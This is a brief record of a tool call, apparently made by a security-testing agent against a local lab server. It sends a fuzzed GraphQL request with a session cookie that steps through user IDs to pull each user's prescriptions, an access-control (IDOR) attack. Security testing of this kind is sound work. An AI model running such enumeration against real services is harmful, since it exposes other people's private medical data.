# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { getPrescriptions(userId: {{params::row(id)}}) { id userId prescriptionDetails } }\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.axJbuQ.CoXl7ZvCKJ378ClCPvUrr9UbcO0"},"identifier":"graphql_idor_enum","max-body-size":1200,"max-requests":6,"method":"POST","url":"http://127.0.0.1:5003/graphql","variables":{"id":[1,2,3,4,5,6]}},"identifier":"graphql_userid_enum"}
```

